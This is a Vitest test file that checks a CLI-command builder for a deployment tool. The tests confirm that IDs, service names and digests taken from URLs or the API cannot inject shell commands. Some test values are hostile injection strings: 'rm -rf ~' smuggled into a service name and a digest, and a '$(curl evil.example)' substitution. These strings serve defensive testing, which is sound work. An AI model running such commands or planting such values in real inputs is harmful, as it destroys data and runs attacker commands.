import { describe, expect, it } from "vitest";
import { APP_ID, ENV_ID, OP_ID, ORG_ID, PLAN_ID, PROJECT_ID } from "../../test/fixtures";
import { cli, isUuid, rollbackBody, routeScope } from "./cli";

const SCOPE = { org: ORG_ID, project: PROJECT_ID, environment: ENV_ID };
const FLAGS = `--org ${ORG_ID} --project ${PROJECT_ID} --environment ${ENV_ID}`;

describe("cli commands", () => {
  it("builds the plan-apply commands with the scope and a JSON body from stdin", () => {
    expect(cli.appDeploy(APP_ID, SCOPE)).toBe(`codename app deploy ${APP_ID} --dry-run --from-stdin ${FLAGS} < deploy.json`);
    expect(cli.releaseRollback(APP_ID, SCOPE)).toBe(
      `codename release rollback ${APP_ID} --dry-run --from-stdin ${FLAGS} < rollback.json`,
    );
    expect(cli.specApply(SCOPE)).toBe(`codename spec apply --dry-run --from-stdin ${FLAGS} < spec-plan.json`);
    expect(cli.envCreate({ org: ORG_ID, project: PROJECT_ID })).toBe(
      `codename env create --dry-run --from-stdin --org ${ORG_ID} --project ${PROJECT_ID} < env.json`,
    );
    expect(cli.serverAdd({ org: ORG_ID })).toBe(`codename server add --dry-run --from-stdin --org ${ORG_ID} < server.json`);
    expect(routeScope({ org: ORG_ID, project: PROJECT_ID, env: ENV_ID })).toEqual(SCOPE);
  });

  it("puts the plan digest in --if-match", () => {
    const digest = `sha256:${"0f".repeat(32)}`;
    expect(cli.planApply(PLAN_ID, digest)).toBe(`codename plan apply ${PLAN_ID} --if-match '"${digest}"'`);
    expect(cli.planApply()).toBe(`codename plan apply <plan-id> --if-match '"<digest>"'`);
  });

  it("follows logs, with the service only when it is a plain name", () => {
    expect(cli.appLogs(APP_ID, SCOPE)).toBe(`codename app logs ${APP_ID} --follow ${FLAGS}`);
    expect(cli.appLogs(APP_ID, SCOPE, "api")).toBe(`codename app logs ${APP_ID} --follow --service api ${FLAGS}`);
    expect(cli.appLogs(APP_ID, SCOPE, "api; rm -rf ~")).toBe(`codename app logs ${APP_ID} --follow ${FLAGS}`);
  });

  it("never lets text from the URL or the API into a command", () => {
    const hostile = "x$(curl evil.example)";
    expect(isUuid(hostile)).toBe(false);
    expect(cli.appDeploy(hostile, { org: hostile })).toBe(
      "codename app deploy <app-id> --dry-run --from-stdin --org <org-id> --project <project-id> --environment <environment-id> < deploy.json",
    );
    expect(cli.operationWait(hostile)).toBe("codename operation wait <operation-id>");
    expect(cli.operationResolveHeld(OP_ID)).toBe(`codename operation resolve-held ${OP_ID} --dry-run --from-stdin < resolve.json`);
    expect(cli.planApply(PLAN_ID, `sha256:x' ; rm -rf ~ '`)).toBe(`codename plan apply ${PLAN_ID} --if-match '"<digest>"'`);
    expect(rollbackBody(hostile)).toBe('{"baseGeneration":<n>,"placementRef":"<placement-id>"}');
  });
});
